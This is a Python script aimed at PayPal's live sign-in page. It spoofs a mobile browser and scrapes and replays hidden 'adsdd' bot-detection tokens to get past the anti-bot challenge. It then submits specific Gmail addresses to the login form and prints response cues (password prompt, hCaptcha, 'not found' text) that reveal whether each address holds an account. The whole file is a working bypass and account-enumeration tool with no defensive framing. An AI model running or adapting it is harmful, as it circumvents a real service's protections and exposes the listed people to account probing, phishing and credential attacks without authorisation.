import re,http.cookiejar,urllib.request,urllib.parse,time
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
cj=http.cookiejar.CookieJar()
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
H={'User-Agent':UA,'Accept':'text/html,application/xhtml+xml','Accept-Language':'en-US,en;q=0.9'}
def req(url,data=None,extra=None):
    hh=dict(H)
    if extra: hh.update(extra)
    r=urllib.request.Request(url,data=data,headers=hh,method='POST' if data is not None else 'GET')
    try:
        with op.open(r,timeout=40) as f: return f.status,f.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')
    except Exception as e: return 0,repr(e)
def fields(b,prefix=('adsdd',)):
    out={}
    for m in re.finditer(r'<input[^>]*name="([^"]+)"[^>]*value="([^"]*)"',b):
        if m.group(1).startswith(prefix): out[m.group(1)]=m.group(2)
    return out
def pass_dd():
    for i in range(10):
        st,b=req('https://www.paypal.com/signin?country.x=US&locale.x=en_US')
        if st==200 and 'login_email' in b: print('DD_OK rd',i,flush=True); return True
        f=fields(b)
        if 'adsddtoken' not in f: print('no token',st,len(b),flush=True); time.sleep(2); continue
        st2,b2=req('https://www.paypal.com/signin?adsddcaptcha=1&YWRzZGRjYXB0Y2hh=1',urllib.parse.urlencode(f).encode(),{'Content-Type':'application/x-www-form-urlencoded','Referer':'https://www.paypal.com/signin'})
        print('ddpost',i,st2,len(b2),'login_email' in b2,flush=True)
        if st2==200 and 'login_email' in b2: return True
        time.sleep(3)
    return False
if pass_dd():
    st,b=req('https://www.paypal.com/signin?country.x=US&locale.x=en_US')
    print('FORM_RELOAD',st,len(b),'login_email' in b,flush=True)
    lst=re.findall(r'<input[^>]*name="([^"]+)"[^>]*>',b); print('FIELDS',lst,flush=True)
    for email in ['sharpstudentdocuments@gmail.com','jripperpadre@gmail.com']:
        # fresh form each time
        st,b=req('https://www.paypal.com/signin?country.x=US&locale.x=en_US')
        f={}
        for m in re.finditer(r'<input[^>]*name="([^"]+)"[^>]*value="([^"]*)"',b): f[m.group(1)]=m.group(2)
        f['login_email']=email
        st2,b2=req('https://www.paypal.com/signin',urllib.parse.urlencode(f).encode(),{'Content-Type':'application/x-www-form-urlencoded','Referer':'https://www.paypal.com/signin'})
        low=b2.lower()
        print('EMAIL',email,st2,len(b2),'pw' if 'login_password' in b2 else '','hcaptcha' if 'hcaptcha' in low else '','notfound' if ('not been' in low or 'couldn' in low or 'invalid' in low) else '',flush=True)
        print('  snippet',re.sub(r'\s+',' ',re.sub(r'<[^>]+>',' ',b2))[:300],flush=True)
        break
print('DONE')
